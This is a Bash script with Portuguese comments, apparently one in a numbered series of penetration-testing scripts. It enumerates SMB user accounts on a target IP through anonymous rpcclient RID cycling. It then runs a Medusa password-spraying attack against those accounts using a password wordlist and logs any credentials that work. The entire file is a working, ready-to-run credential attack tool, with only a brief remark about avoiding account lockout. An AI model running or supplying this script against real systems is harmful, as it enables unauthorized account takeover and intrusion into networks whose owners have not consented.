#!/bin/bash
# ==============================================================================
# 04_smb_password_spray.sh
# Enumeração de usuários via RID cycling (SMB) + password spraying com Medusa.
#
# Uso:
#   chmod +x 04_smb_password_spray.sh
#   ./04_smb_password_spray.sh <IP_DO_ALVO>
# ==============================================================================

set -euo pipefail

ALVO="${1:-}"
PASSWORDS="../wordlists/passwords.txt"
ENUM_USERS="smb_users_enumerados_${ALVO}.txt"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  exit 1
fi

echo "[+] Enumerando usuários SMB via rpcclient (RID cycling)..."
for rid in $(seq 500 1100); do
  rpcclient -U "" -N "$ALVO" -c "lookupsids S-1-5-21-0-0-0-$rid" 2>/dev/null \
    | grep -i "SidTypeUser" | awk -F'\\' '{print $2}' | awk -F' ' '{print $1}'
done | sort -u > "$ENUM_USERS"

echo "[+] Usuários enumerados salvos em $ENUM_USERS"
cat "$ENUM_USERS"

echo
echo "[+] Iniciando password spraying (1 senha comum por vez em todos os usuários) via Medusa..."
echo "[!] Password spraying de verdade = poucas senhas, muitos usuários, para evitar lockout."

medusa -h "$ALVO" \
       -U "$ENUM_USERS" \
       -P "$PASSWORDS" \
       -M smbnt \
       -t 2 \
       -f \
       -O "smb_resultado_${ALVO}.log"

echo "[+] Ataque finalizado. Resultado salvo em smb_resultado_${ALVO}.log"
